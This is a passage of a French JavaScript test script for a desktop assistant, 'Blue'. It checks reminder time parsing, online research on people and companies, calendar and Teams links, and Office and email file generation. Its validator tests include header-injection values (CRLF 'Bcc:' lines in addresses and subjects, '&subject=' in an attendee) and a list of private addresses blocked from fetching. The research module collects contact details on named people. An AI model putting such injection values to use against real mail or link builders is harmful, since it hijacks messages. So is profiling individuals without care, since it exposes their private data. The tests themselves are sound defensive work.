        'les mots du temps d\'un rappel, lus sur le poste : durées (2h30, une demi-heure, un quart d\'heure, en lettres), heures (9 heures, 9:30, 8h du soir, midi, minuit), jours (ce soir, demain matin, lundi, le 15 novembre, le 20/11), et le texte rendu sans eux', { faux, textes });
      const passes = ['aujourd\'hui à 8h', 'à 9h ce matin'].map(t => Q.lire(t, now)), heures = ['tous les lundis à 9h', 'tous les soirs', 'chaque matin à 7h30'].map(t => Q.heure(t));
      /* une avance sur l'instant dit (le propriétaire, 14/11/2026 : « préviens-moi 10 minutes avant ma réunion de 15h » sonnait à 15 h) */
      const avances = [['10 minutes avant ma réunion de 15h', j(10, 13, 14, 50)], ['une heure avant le train de demain à 9h', j(10, 14, 8)], ['un quart d\'heure avant la réunion de lundi à 10h', j(10, 16, 9, 45)], ['5 min avant midi', j(10, 13, 11, 55)]];
      const fauxAv = avances.filter(([t, v]) => Q.lire(t, now).quand !== v).map(([t, v]) => [t, new Date(v).toString().slice(0, 21), Q.lire(t, now).quand && new Date(Q.lire(t, now).quand).toString().slice(0, 21)]);
      const resteAv = Q.lire('Préviens-moi 10 minutes avant ma réunion de 15h', now).reste, troptard = Q.lire('20 minutes avant 10h10', now);
      chk(!fauxAv.length && resteAv === 'Préviens-moi ma réunion' && troptard.passe && troptard.quand === null && Q.lire('à 15h', now).quand === j(10, 13, 15),
        'une avance sur l\'instant dit : « 10 minutes avant ma réunion de 15h » sonne à 14 h 50 (« une heure avant », « un quart d\'heure avant ») ; le texte du rappel garde « ma réunion » ; une avance qui tombe dans le passé est dite, pas devinée', { fauxAv, resteAv, troptard });
      chk(passes.every(r => r.passe && r.quand === null) && Q.lire('dans un hôtel', now).quand === null && Q.lire('d\'appeler le garage', now).quand === null && JSON.stringify(heures) === '[[9,0],[18,0],[7,30]]',
        'une heure déjà passée d\'un jour dit n\'est pas devinée ; « dans un hôtel » n\'est pas une durée ; un rappel qui revient prend l\'heure dite ou celle du moment (le soir, 18 h)', { passes, heures });
    }
  }
  console.log('═══ SE RENSEIGNER EN LIGNE : LA DEMANDE, LES SOURCES, CE QU\'ON GARDE (dans Node seul, 04/12/2026)');
  {
    /* (04/12/2026, le propriétaire : « qu'il fasse des recherches sur un client, une personne, une entreprise en ligne et
       enregistre ces informations là où je lui demande », en Afrique comme en France ; LinkedIn : le lien seul) */
    let Rh = null; try { Rh = require(path.join(__dirname, '..', 'bureau', 'recherche.js')); } catch (e) { }
    if (!Rh) chk(false, 'se renseigner en ligne (bureau/recherche.js) se charge');
    else {
      const a = t => Rh.analyser(t), d = x => x ? [x.cible, x.genre, x.lieu, x.pays ? x.pays.code : '', x.ou ? x.ou.genre + ':' + x.ou.nom : ''].join('|') : null;
      const CAS = [['Renseigne-toi sur la société Lumo à Lomé et enregistre ses coordonnées dans mes contacts', 'Lumo|entreprise|Lomé|TG|contacts:vos contacts'],
        ['fais des recherches sur Awa Koffi, directrice chez Lumo', 'Awa Koffi|||||'.slice(0, -1)],
        ['trouve les coordonnées de l\'entreprise Batik Services au Sénégal', 'Batik Services|entreprise|Sénégal|SN|'],
        ['Cherche des informations sur Kofi Mensah et ajoute-le dans mon fichier prospects.xlsx', 'Kofi Mensah||||fichier:prospects.xlsx'],
        ['renseignez-vous sur le client Jean Dupont et mettez-le dans HubSpot', 'Jean Dupont|personne|||nomme:HubSpot'],
        ['fais une recherche sur Nova Énergie puis enregistre dans Outlook', 'Nova Énergie||||outlook:Outlook'],
        ['trouve tout ce que tu peux sur Nova Énergie et note ça dans le tableau des prospects', 'Nova Énergie||||fichier:prospects'],
        ['trouve le numéro de téléphone de la clinique Sainte Anne à Abidjan', 'clinique Sainte Anne|entreprise|Abidjan|CI|']];
      const faux = CAS.filter(([t, v]) => d(a(t)) !== v).map(([t, v]) => [t, v, d(a(t))]);
      const pasRech = ['je cherche Awa_Mireille_Koffi.jpg', 'cherche GTA 6 sur youtube', 'trouve les infos de mon dernier fichier', 'donne-moi des infos sur la météo à Lomé', 'quelles sont les infos sur moi', 'cherche des infos sur ta configuration'].filter(t => a(t));
      const q = Rh.requetesWeb(a(CAS[0][0])), qFr = Rh.requetesWeb({ cible: 'Lumo', genre: 'entreprise', lieu: 'Paris', precision: '', pays: Rh.paysDe('Paris') }), reg = Rh.registres(a(CAS[0][0])).map(x => x.service);
      chk(!faux.length && !pasRech.length && q.some(x => /site:goafricaonline\.com/.test(x)) && q.some(x => /site:linkedin\.com\/company/.test(x)) && !qFr.some(x => /goafricaonline/.test(x))
        && reg.join(',') === 'wikidata,osm' && Rh.registres({ cible: 'Lumo', genre: 'entreprise', lieu: 'Paris', pays: Rh.paysDe('Paris') }).map(x => x.service).join(',') === 'registre,wikidata,osm',
        'la demande : qui (une personne, une entreprise), où (« à Lomé » dit le Togo), où l\'enregistrer (ses contacts, un fichier, Outlook, un CRM nommé) ; ni un fichier du poste, ni la météo, ni « moi » ; une entreprise d\'Afrique cherche aussi dans Go Africa Online, une de France dans le registre des entreprises ; LinkedIn par son lien',
        { faux, pasRech, q, qFr, reg });
      /* ce qu'on garde de l'IA : ce que la source citée dit, rien d'autre */
      const S = [{ n: 1, titre: 'Lumo', url: 'https://www.lumo.tg/nous-contacter', texte: 'Lumo SARL, Lomé. Contact : Tél. (+228) 22 21 00 00, info@lumo.tg. Directrice générale : Awa Koffi.', genre: 'page' },
        { n: 2, titre: 'Lumo | LinkedIn', url: 'https://www.linkedin.com/company/lumo-tg', extrait: '', genre: 'resultat' }];
      const v = Rh.valider(JSON.stringify({ fiches: [{ nom: 'Lumo SARL', genre: 'entreprise', telephones: [{ v: '+228 22 21 00 00', s: 1 }, { v: '+228 99 88 77 66', s: 1 }], courriels: [{ v: 'info@lumo.tg', s: 1 }, { v: 'direction@lumo.tg', s: 1 }, { v: 'info@lumo.tg', s: 2 }],
        site: { v: 'lumo.tg', s: 1 }, linkedin: { v: 'https://www.linkedin.com/company/lumo-tg/', s: 2 }, poste: { v: 'PDG', s: 1 }, ville: { v: 'Lomé', s: 1 } }, { nom: 'Invente', linkedin: { v: 'https://www.linkedin.com/in/personne-inventee', s: 2 } }] }), S);
      const f = v[0] || {};
      const brut = Rh.valider('voici : {"fiches":[{"nom":"Lumo","telephones":[{"v":"22 21 00 00","s":1}]}]} fin', S);
      const prive = ['127.0.0.1', '10.1.2.3', '192.168.0.4', '172.20.0.1', '169.254.1.1', '::1', 'fd00::1', '::ffff:192.168.1.2', '0.0.0.0'].every(Rh.adressePrivee) && !['8.8.8.8', '2a00:1450:4007::1', '41.207.160.1'].some(Rh.adressePrivee);
      const pages = Rh.pagesALire([{ url: 'https://www.linkedin.com/in/x' }, { url: 'https://www.facebook.com/lumo' }, { url: 'https://lumo.tg/a' }, { url: 'https://www.lumo.tg/b' }, { url: 'https://annuaire.exemple/x.pdf' }, { url: 'https://goafricaonline.com/tg/1' }], ['https://lumo.tg/'], 6);
      chk(v.length === 1 && f.telephones.length === 1 && f.telephones[0].v === '+228 22 21 00 00' && f.courriels.map(x => x.v).join() === 'info@lumo.tg' && f.site && f.linkedin && !f.poste && f.ville && f.ville.v === 'Lomé'
        && brut.length === 1 && brut[0].telephones.length === 1 && prive && pages.join(' ') === 'https://lumo.tg/ https://goafricaonline.com/tg/1',
        'de la réponse de l\'IA, Blue ne garde que ce que la source citée dit (un numéro, une adresse, un poste inventés tombent ; un profil LinkedIn absent des résultats tombe) ; une adresse privée n\'est jamais lue ; ni LinkedIn ni Facebook ne sont lus, un site une fois',
        { v, brut, prive, pages });
      /* les résultats d'un moteur, les registres, et où l'écrire */
      const dd = Rh.ddg('<a rel="nofollow" class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fwww.lumo.tg%2F&amp;rut=x">Lumo &amp; Fils</a><a class="result__snippet" href="x">Lumo à Lomé. Tél : +228 22 21 00 00</a>');
      const fr = Rh.registreFr({ results: [{ siren: '123456789', nom_complet: 'LUMO', siege: { adresse: '1 RUE DU PORT 13002 MARSEILLE' }, dirigeants: [{ nom: 'KOFFI', prenoms: 'AWA', qualite: 'Présidente', date_de_naissance: '1980-01', type_dirigeant: 'personne physique' }], opposition_diffusion_commerciale: true }] });
      const ligne = Rh.versLigne(f, S, ['Société', 'Tél', 'Mail', 'Divers'], '04/12/2026'), defaut = Rh.versLigne(f, S, null, '04/12/2026'), ol = Rh.versOutlook(f, S), ct = Rh.versContact(f, S, '04/12/2026');
      const loc = Rh.extraireLocal({ cible: 'Lumo', genre: 'entreprise' }, [{ n: 1, titre: 'Lumo · Wikidata', url: 'https://www.wikidata.org/wiki/Q1', texte: 'Lumo : entreprise\nSite officiel : https://lumo.tg', genre: 'registre' }, { n: 2, titre: 'Contact', url: 'https://lumo.tg/contact', texte: 'Écrivez à contact@lumo.tg ou x@gmail.com. Tél : +228 22 21 00 00', genre: 'page' }]);
      chk(dd.length === 1 && dd[0].url === 'https://www.lumo.tg/' && /\+228/.test(dd[0].extrait) && fr.length === 1 && !/1980/.test(fr[0].texte) && fr[0].refusProspection && /AWA KOFFI \(Présidente\)/.test(fr[0].texte)
        && ligne.join('|') === 'Lumo SARL|+228 22 21 00 00|info@lumo.tg|' && defaut.length === Rh.ENTETES.length && ol.companyName === 'Lumo SARL' && ol.businessPhones[0] === '+228 22 21 00 00' && /Sources/.test(ol.personalNotes)
        && ct.telephone === '+228 22 21 00 00' && ct.profil && ct.sources.length === 2 && loc.length === 1 && loc[0].courriels.map(x => x.v).join() === 'contact@lumo.tg' && loc[0].telephones.length === 1,
        'les résultats de DuckDuckGo lus ; le registre des entreprises sans la date de naissance d\'un dirigeant, son refus de la prospection dit ; une ligne de tableau rangée sous les titres du fichier ; un contact Outlook ; sans IA, le site officiel lu par des règles (ses seules adresses à lui)',
        { dd, fr, ligne, ol, ct, loc });
    }
  }
  console.log('═══ LA MÉMOIRE D\'EXPÉRIENCE : SES RÈGLES (dans Node seul, 04/12/2026)');
  {
    /* une interface mise à jour : la réussite suivante remplace la recette du même but ; un indice qui ne mène nulle part
       plus souvent qu'il n'a réussi (deux fois au moins) s'efface ; oublier un site est exact (« aide.exemple » n'emporte pas
       « x.aide.exemple ») ; un fichier abîmé ou étranger se lit comme une mémoire vide */
    let E = null; try { E = require(path.join(__dirname, '..', 'bureau', 'experience.cjs')); } catch (e) { }
    if (!E) chk(false, 'la mémoire d\'expérience (bureau/experience.cjs) se charge');
    else {
      const g = (o, c, u) => E.geste(o, {}, c, u || 'https://aide.exemple/sn/');
      const tache = 'Prépare un ticket « imprimante » dans Servix (https://aide.exemple/sn/)';
      let m = E.apprendre({}, { tache, reussi: true, le: '01/12/2026', etapes: [g('cliquer', 'Signaler un incident'), g('remplir', 'Titre')] });
      m = E.apprendre(m, { tache: tache.replace('imprimante', 'écran'), reussi: true, le: '04/12/2026', etapes: [g('cliquer', 'Nouveau ticket'), g('remplir', 'Sujet')] });
      const maj = E.rappel(m, 'aide.exemple');
      m = E.apprendre(m, { tache: 'Ouvre mes demandes', reussi: true, le: '04/12/2026', etapes: [g('cliquer', 'Mes demandes', 'https://x.aide.exemple/')] });
      let r1 = E.apprendre(m, { tache, reussi: false, indices: ['aide.exemple'] }), r2 = E.apprendre(r1, { tache, reussi: false, indices: ['aide.exemple'] }), r3 = E.apprendre(r2, { tache, reussi: false, indices: ['aide.exemple'] });
      const o = E.oublier(m, 'aide.exemple');
      const abime = E.propre({ lieux: { 'mauvais lieu!': [{ but: 'x', etapes: [] }], 'ok.exemple': [{ but: 5 }, { but: 'b', etapes: [{ g: 'executer', c: 'x' }, { g: 'cliquer', c: 'Tél. 22 21 00 00' }] }] } });
      chk(/clique « Nouveau ticket » ; 2\. remplit « Sujet »/.test(maj) && !/Signaler un incident/.test(maj) && /réussi 2 fois, le 04\/12\/2026/.test(maj)
        && !!r1.lieux['aide.exemple'] && r1.lieux['aide.exemple'][0].rate === 1 && !!r2.lieux['aide.exemple'] && !r3.lieux['aide.exemple'] && !!r3.lieux['x.aide.exemple']
        && JSON.stringify(o.oublies) === '["aide.exemple"]' && !!o.memoire.lieux['x.aide.exemple']
        && JSON.stringify(abime) === '{"version":1,"lieux":{"ok.exemple":[{"but":"b","etapes":[{"g":"cliquer","c":"Tél. …"}],"fait":0,"rate":0,"le":""}]}}'
        && E.geste('touche', { touche: 'motdepasse' }, '', 'https://aide.exemple/') === null && E.geste('cliquer', {}, 'x', 'file:///C:/a.html') === null,
        'la mémoire d\'expérience : l\'interface mise à jour remplace la recette (la nouvelle suite de gestes, ses réussites comptées) ; plus d\'échecs que de réussites (deux au moins) l\'effacent ; oublier un site est exact ; un fichier abîmé se lit sans ce qui n\'est pas un geste, sans numéro ; ni une touche inconnue ni une page locale ne s\'apprennent',
        { maj, r2: r2.lieux['aide.exemple'], r3: Object.keys(r3.lieux), oublies: o.oublies, abime });
    }
  }

  console.log('═══ UNE RÉUNION, UN RENDEZ-VOUS (dans Node seul)');
  {
    /* le propriétaire, 13/11/2026 : « planifier une réunion dans Teams, ajouter un truc à mon agenda ». La phrase est lue
       sur le poste (bureau/reunion.js, les mots du temps par quand.js) ; le processus principal revoit ce que la page
       demande, puis écrit lui-même l'adresse de Teams ou le fichier .ics */
    let RV = null, Q = null; try { RV = require(path.join(__dirname, '..', 'bureau', 'reunion.js')); Q = require(path.join(__dirname, '..', 'bureau', 'quand.js')); } catch (e) { }
    if (!RV || !Q) chk(false, 'les réunions et les rendez-vous (bureau/reunion.js) se chargent');
    else {
      const now = new Date(2026, 10, 13, 10, 0).getTime(), j = (d, h, mi) => new Date(2026, 10, d, h || 0, mi || 0).getTime();
      const CAS = [
        ['Planifie une réunion Teams demain à 15h avec paul@exemple.fr et marie.durand@exemple.fr sur le budget', 'teams', 'Le budget', j(14, 15), j(14, 16), false, 'paul@exemple.fr,marie.durand@exemple.fr'],
        ['Ajoute à mon agenda : dentiste vendredi à 14h', 'agenda', 'Dentiste', j(20, 14), j(20, 15), false, ''],
        ['Ajoute un rendez-vous demain à 10h chez le coiffeur', 'agenda', 'Rendez-vous chez le coiffeur', j(14, 10), j(14, 11), false, ''],
        ['Mets dans mon calendrier le déjeuner avec Paul jeudi à 12h30', 'agenda', 'Déjeuner avec Paul', j(19, 12, 30), j(19, 13, 30), false, ''],
        ['Bloque-moi un créneau jeudi de 14h à 16h pour le rapport', 'agenda', 'Le rapport', j(19, 14), j(19, 16), false, ''],
        ['Organise une visio avec l\'équipe lundi à 10h pendant 45 minutes', 'teams', 'Visio avec l\'équipe', j(16, 10), j(16, 10, 45), false, ''],
        ['Peux-tu planifier un point Teams avec paul@exemple.fr jeudi à 9h30 ?', 'teams', 'Point', j(19, 9, 30), j(19, 10, 30), false, 'paul@exemple.fr'],
        ['Crée une réunion d\'une heure et demie mardi à 9h au sujet du recrutement', 'agenda', 'Le recrutement', j(17, 9), j(17, 10, 30), false, ''],
        ['Ajoute à mon agenda : congés le 24 décembre', 'agenda', 'Congés', new Date(2026, 11, 24).getTime(), new Date(2026, 11, 25).getTime(), true, ''],
        ['Programme une réunion dans 10 minutes', 'agenda', 'Réunion', now + 6e5, now + 6e5 + 36e5, false, '']];
      const vu = t => { const r = RV.lire(t, Q, now); return r && [r.quoi, r.sujet, r.debut, r.fin, r.journee, r.invites.join(), r.manque].join('|'); };
      const faux = CAS.filter(c => vu(c[0]) !== c.slice(1).concat([null]).join('|')).map(c => [c[0], vu(c[0])]);
      /* l'affaire d'un autre outil, ou de personne */
      const pris = ['Programme un rappel pour la réunion de 15h', 'Crée un fichier réunion.txt avec bonjour', 'Mets le point sur la table', 'Quand est ma prochaine réunion ?', 'Rappelle-moi la réunion de demain', 'Crée un dossier Réunions', 'Dans Outlook, crée une réunion demain', 'Note que la réunion est reportée'].filter(t => RV.lire(t, Q, now));
      const manques = ['Planifie une réunion Teams lundi', 'Planifie une réunion', 'Ajoute un rendez-vous aujourd\'hui à 8h'].map(t => (RV.lire(t, Q, now) || {}).manque);
      const sansTeams = RV.lire(CAS[0][0], Q, now, { agenda: true }), duModele = RV.depuis({ type: 'réunion Teams', quand: 'mardi à 11h', sujet: 'recrutement', avec: 'awa@exemple.fr' }, Q, now);
      chk(!faux.length && !pris.length && manques.join() === 'heure,quand,passe' && sansTeams.quoi === 'agenda' && sansTeams.invites.length === 2
        && [duModele.quoi, duModele.sujet, duModele.debut, duModele.fin, duModele.invites.join()].join('|') === ['teams', 'Recrutement', j(17, 11), j(17, 12), 'awa@exemple.fr'].join('|'),
        'une réunion ou un rendez-vous, lus sur le poste : Teams s\'il est en ligne ou a des invités, sinon l\'agenda ; le sujet, le jour, l\'heure, une plage (« de 14h à 16h »), une durée, la journée entière ; un rappel, un fichier ou une question ne sont pas pris ; sans jour ou sans heure, il le demande', { faux, pris, manques, sansTeams: sansTeams.quoi, duModele });
      /* le processus principal : rien que ce qui a la forme d'un rendez-vous ; l'adresse de Teams, écrite par lui */
      const bon = RV.lire(CAS[0][0], Q, now), v = RV.valide(bon, now), u = new URL(RV.lienTeams(v)), brut = RV.lienTeams(RV.valide(Object.assign({}, bon, { sujet: 'Point budget & co + suite' }), now));
      const refuse = o => { try { RV.valide(Object.assign({}, bon, o), now); return false; } catch (e) { return true; } };
      const refus = [{ quoi: 'autre' }, { sujet: '' }, { sujet: 'x'.repeat(201) }, { sujet: 5 }, { fin: bon.debut }, { fin: bon.debut + 40 * 864e5 }, { debut: now - 3 * 864e5 }, { debut: 'demain' }, { invites: ['https://exemple.fr/?a=b'] }, { invites: ['paul@exemple.fr&subject=autre'] }, { invites: 'paul@exemple.fr' }, { invites: new Array(31).fill(0).map((x, i) => 'a' + i + '@exemple.fr') }].map(refuse);
      chk(u.origin === 'https://teams.microsoft.com' && u.pathname === '/l/meeting/new' && u.searchParams.get('subject') === 'Le budget' && /^\d{4}-\d\d-\d\dT\d\d:\d\d:00[+-]\d\d:\d\d$/.test(u.searchParams.get('startTime'))
        && new Date(u.searchParams.get('startTime')).getTime() === bon.debut && new Date(u.searchParams.get('endTime')).getTime() === bon.fin && u.searchParams.get('attendees') === 'paul@exemple.fr,marie.durand@exemple.fr'
        && /\?subject=Point%20budget%20%26%20co%20%2B%20suite&/.test(brut) && !/[+ ]/.test(brut) && refus.every(Boolean) && RV.valide(Object.assign({}, bon, { sujet: 'Bud\u0000get\r\nX' }), now).sujet === 'Bud get X',
        'l\'adresse de Teams, écrite par le processus principal : sa fenêtre de nouvelle réunion, le sujet, les deux heures (ISO 8601, le décalage du poste), les invités ; jamais de « + » pour une espace ; une demande qui n\'a pas la forme d\'un rendez-vous est refusée (une adresse qui n\'en est pas une, une fin avant son début, un sujet vide)', { lien: u.href, brut, refus });
      /* le fichier .ics : relu par le lecteur de Blue, il rend le même événement */
      const longue = Object.assign({}, v, { sujet: 'Comité de pilotage élargi ; budget, recrutement et déménagement des équipes de Lomé à Cotonou, premier semestre' });
      const texte = RV.ics(longue, { uid: 'essai', maintenant: now }), relu = A ? A.entre(A.lire(texte), bon.debut - 864e5, bon.debut + 864e5) : [];
      const entier = RV.ics(RV.valide(RV.lire(CAS[8][0], Q, now), now), { uid: 'entier', maintenant: now }), reluE = A ? A.entre(A.lire(entier), new Date(2026, 11, 23).getTime(), new Date(2026, 11, 26).getTime()) : [];
      chk(texte.split('\r\n').every(l => Buffer.byteLength(l) <= 75) && !/[^\r]\n/.test(texte) && /^BEGIN:VCALENDAR\r\nVERSION:2\.0\r\n/.test(texte) && /\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n$/.test(texte) && /\r\nDESCRIPTION:Avec paul@exemple\.fr\\, marie\.durand@exemple\.fr\r\n/.test(texte)
        && relu.length === 1 && relu[0].titre === longue.sujet && relu[0].debut === bon.debut && relu[0].fin === bon.fin && !relu[0].journee
        && reluE.length === 1 && reluE[0].journee && reluE[0].titre === 'Congés' && reluE[0].debut === new Date(2026, 11, 24).getTime() && reluE[0].fin === new Date(2026, 11, 25).getTime(),
        'le fichier .ics d\'un rendez-vous : des lignes de 75 octets au plus, pliées, et le même événement une fois relu (un sujet long et accentué avec « ; » et « , », ses heures ; une journée entière)', { relu, reluE, lignes: texte.split('\r\n').filter(l => Buffer.byteLength(l) > 75) });
    }
  }
  console.log('═══ UN WORD, UN POWERPOINT, UN COURRIEL (dans Node seul)');
  {
    /* le propriétaire, 13/11/2026 : « continue avec le Word et le PowerPoint, envoyer un mail avec pièce jointe ». Les
       fichiers se fabriquent sur le poste (bureau/office.cjs, sans dépendance) ; le courriel se prépare
       (bureau/courriel.cjs), et c'est la messagerie de la personne qui l'envoie */
    let O = null, C = null; try { O = require(path.join(__dirname, '..', 'bureau', 'office.cjs')); C = require(path.join(__dirname, '..', 'bureau', 'courriel.cjs')); } catch (e) { }
    if (!O || !C) chk(false, 'les documents et le courriel (bureau/office.cjs, bureau/courriel.cjs) se chargent');
    else {
      const B = O.plan(MARKDOWN_ESSAI), date = new Date(2026, 10, 13, 10, 0), W = dezip(O.docx(B, { date })) || {}, doc = W['word/document.xml'] || '', num = W['word/numbering.xml'] || '';
      const style = n => (doc.match(new RegExp('<w:pStyle w:val="' + n + '"/>', 'g')) || []).length;
      chk(B.map(b => b.t + (b.n != null ? b.n : '')).join(' ') === 'h1 p h2 puce0 puce0 puce1 h2 num num h2 table p' && B[10].lignes.length === 3 && B[10].lignes[1].join('|') === 'Matériel|40 000 €'
        && Object.keys(W).join(' ') === '[Content_Types].xml _rels/.rels word/document.xml word/_rels/document.xml.rels word/styles.xml word/numbering.xml docProps/core.xml' && Object.values(W).every(bienForme)
        && style('Title') === 1 && style('Heading2') === 3 && style('ListParagraph') === 5 && /<w:pStyle w:val="Title"\/><\/w:pPr><w:r><w:t xml:space="preserve">Compte rendu du comité<\/w:t>/.test(doc)
        && /<w:rPr><w:b\/><w:bCs\/><\/w:rPr><w:t xml:space="preserve">premier semestre<\/w:t>/.test(doc) && /<w:i\/><w:iCs\/><\/w:rPr><w:t xml:space="preserve">janvier<\/w:t>/.test(doc) && /<w:ilvl w:val="1"\/><w:numId w:val="1"\/>/.test(doc)
        && (doc.match(/<w:numId w:val="2"\/>/g) || []).length === 2 && /<w:num w:numId="2"><w:abstractNumId w:val="1"\/><w:lvlOverride w:ilvl="0"><w:startOverride w:val="1"\/>/.test(num)
        && (doc.match(/<w:tr>/g) || []).length === 3 && /40 000 €/.test(doc) && /&lt;balise&gt; &amp; « guillemets »/.test(doc) && /<dc:title>Compte rendu du comité<\/dc:title>/.test(W['docProps/core.xml'] || '') && /w:styleId="Heading1"><w:name w:val="heading 1"\/>/.test(W['word/styles.xml'] || ''),
        'un document Word fabriqué sur le poste : le texte rangé en titres, paragraphes, listes (deux niveaux, une numérotée qui repart de 1) et tableau ; l\'archive et ses sept pièces, chacune un XML bien formé ; le titre, le gras, l\'italique, les caractères protégés', { blocs: B.map(b => b.t + (b.n != null ? b.n : '')).join(' '), pieces: Object.keys(W), malFormees: Object.keys(W).filter(k => !bienForme(W[k])), styles: [style('Title'), style('Heading2'), style('ListParagraph')] });
      const longue = O.plan('# Plan\n\n## Les points\n\n' + new Array(30).fill(0).map((x, i) => '- le point numéro ' + (i + 1)).join('\n')), D = O.diapositives(longue), Pz = dezip(O.pptx(B, { date })) || {}, pres = Pz['ppt/presentation.xml'] || '', typesP = Pz['[Content_Types].xml'] || '';
      const diapos = Object.keys(Pz).filter(k => /^ppt\/slides\/slide\d+\.xml$/.test(k));
      chk(diapos.length === 4 && Object.values(Pz).every(bienForme) && ['ppt/presentation.xml', 'ppt/slideMasters/slideMaster1.xml', 'ppt/slideLayouts/slideLayout1.xml', 'ppt/slideLayouts/slideLayout2.xml', 'ppt/theme/theme1.xml', 'ppt/_rels/presentation.xml.rels', 'docProps/core.xml'].every(k => !!Pz[k])
        && (pres.match(/<p:sldId /g) || []).length === 4 && (typesP.match(/presentationml\.slide\+xml/g) || []).length === 4 && diapos.every((k, i) => new RegExp('slideLayout' + (i ? 2 : 1) + '\\.xml').test(Pz[k.replace('slides/', 'slides/_rels/') + '.rels'] || ''))
        && /<p:ph type="ctrTitle"\/>[\s\S]*<a:t>Compte rendu du comité<\/a:t>[\s\S]*<a:t>Réunion du 13 novembre, salle B\.<\/a:t>/.test(Pz['ppt/slides/slide1.xml']) && /<a:t>Décisions<\/a:t>[\s\S]*b="1" dirty="0"\/><a:t>premier semestre<\/a:t>[\s\S]*<a:pPr lvl="1"\/>[\s\S]*un profil confirmé/.test(Pz['ppt/slides/slide2.xml'])
        && /<a:t>1\. Envoyer le compte rendu\.<\/a:t>/.test(Pz['ppt/slides/slide3.xml']) && /Matériel  ·  40 000 €/.test(Pz['ppt/slides/slide4.xml']) && /&lt;balise&gt; &amp;/.test(Pz['ppt/slides/slide4.xml'])
        && D.pages.length === 4 && D.pages.every(d => d.lignes.length <= 9) && D.pages.map(d => d.titre).join(' | ') === 'Les points | Les points (suite) | Les points (suite) | Les points (suite)' && O.resume(B, 'pptx') === '4 diapositives : « Compte rendu du comité », puis « Décisions », « Prochaines étapes », « Budget »',
        'une présentation PowerPoint fabriquée sur le poste : la diapositive de titre (le titre, sa première phrase), puis une par titre, ses points sur deux niveaux ; le masque, ses deux dispositions, le thème et chaque diapositive reliés, tous bien formés ; une liste trop longue se poursuit sur les suivantes', { diapos, malFormees: Object.keys(Pz).filter(k => !bienForme(Pz[k])), suite: D.pages.map(d => d.titre + ' ' + d.lignes.length), resume: O.resume(B, 'pptx') });
      /* le courriel : rien que des adresses, un objet, un texte et des fichiers désignés ; « mailto: » sans pièce jointe, un brouillon .eml avec */
      const refuse = o => { try { C.valide(Object.assign({ a: [], objet: '', corps: '', pieces: [] }, o)); return false; } catch (e) { return true; } };
      const refus = [{ a: ['pas une adresse'] }, { a: ['a@exemple.fr\r\nBcc: x@exemple.fr'] }, { a: 'a@exemple.fr' }, { objet: 5 }, { objet: 'x'.repeat(201) }, { corps: 'x'.repeat(20001) }, { pieces: [{ r: 0 }] }, { pieces: [{ r: -1, p: 'a.txt' }] }, { pieces: new Array(6).fill({ r: 0, p: 'a.txt' }) }].map(refuse);
      const m = C.valide({ a: ['paul@exemple.fr', 'Awa.Koffi+rh@exemple.fr', 'PAUL@exemple.fr'], objet: 'Compte rendu du comité de pilotage : budget, recrutement et déménagement des équipes de Lomé\r\nBcc: x@exemple.fr', corps: 'Bonjour Paul,\r\n\r\nVoici le compte rendu. À bientôt !', pieces: [{ r: 0, p: 'a.docx' }] });
      const piece = Buffer.from(O.docx(B, { date })), texte = C.eml(m, [{ nom: 'Compte rendu (novembre).docx', donnees: piece }], { borne: 'essai', date }), parties = texte.split('------=_Blue_essai');
      const decode = x => x.replace(/=\?UTF-8\?B\?([^?]*)\?=(?:\r\n )?/g, (z, b) => Buffer.from(b, 'base64').toString('utf8'));
      const enTete = n => decode((new RegExp('^' + n + ': ((?:.*)(?:\\r\\n .*)*)', 'm').exec(parties[0]) || [])[1] || '');
      const joint = Buffer.from(((parties[2] || '').split('\r\n\r\n')[1] || '').replace(/\r\n/g, ''), 'base64'), corpsDit = Buffer.from(((parties[1] || '').split('\r\n\r\n')[1] || '').replace(/\r\n/g, ''), 'base64').toString('utf8');
      chk(refus.every(Boolean) && m.a.join() === 'paul@exemple.fr,Awa.Koffi+rh@exemple.fr' && !/[\r\n]/.test(m.objet) && /^X-Unsent: 1\r\n/.test(texte) && /^To: paul@exemple\.fr,\r\n Awa\.Koffi\+rh@exemple\.fr\r\n/m.test(texte) && !/^Bcc:/m.test(texte)
        && enTete('Subject') === m.objet && /Lomé Bcc: x@exemple\.fr$/.test(m.objet) && corpsDit === 'Bonjour Paul,\r\n\r\nVoici le compte rendu. À bientôt !\r\n' && parties.length === 4 && /^--\r\n$/.test(parties[3])
        && /Content-Type: application\/vnd\.openxmlformats-officedocument\.wordprocessingml\.document;/.test(parties[2]) && /Content-Disposition: attachment;\r\n filename="Compte rendu \(novembre\)\.docx"/.test(parties[2]) && joint.equals(piece)
        && C.lien(C.valide({ a: ['paul@exemple.fr', 'awa+rh@exemple.fr'], objet: 'Point & suite', corps: 'Bonjour,\nà demain ?', pieces: [] })) === 'mailto:paul@exemple.fr,awa%2Brh@exemple.fr?subject=Point%20%26%20suite&body=Bonjour%2C%0D%0A%C3%A0%20demain%20%3F' && C.lien(C.valide({ a: [], objet: '', corps: '', pieces: [] })) === 'mailto:',
        'un courriel préparé : ce qui n\'a pas la forme d\'un message est refusé (une adresse qui porte un autre en-tête, un fichier mal désigné) ; sans pièce jointe, une adresse « mailto: » ; avec, un brouillon .eml (X-Unsent) dont l\'objet accentué, le texte et la pièce jointe se relisent à l\'identique', { refus, a: m.a, objet: enTete('Subject'), corps: corpsDit, parties: parties.length, joint: joint.length + '/' + piece.length });
    }
  }
  console.log('═══ LES SERVEURS MCP DU PILOTAGE (dans Node seul)');
  {
    /* le propriétaire, 18/11/2026 : « implémente MCP Windows pour Blue pour qu'il puisse manipuler plus facilement dans
       l'environnement Windows ; MCP pour les navigateurs Chrome et Edge ». Le client MCP (bureau/mcp.cjs) contre un faux
       serveur (verif/faux-mcp.cjs, les noms et les schémas des vrais, outils interdits compris), puis la boucle du
       pilotage avec leurs outils : ses garde-fous, ce qui n'est jamais offert ni appelé, ce qui ne part jamais */
    let M = null, P = null; try { M = require(path.join(__dirname, '..', 'bureau', 'mcp.cjs')); P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    if (!M || !P) chk(false, 'le client MCP (bureau/mcp.cjs) se charge');
    else {
      const dM = fs.mkdtempSync(path.join(os.tmpdir(), 'blue-mcp-')), jM = path.join(dM, 'journal.jsonl'), FAUX = path.join(__dirname, 'faux-mcp.cjs');
      const journalM = () => { try { return fs.readFileSync(jM, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l)); } catch (e) { return []; } };
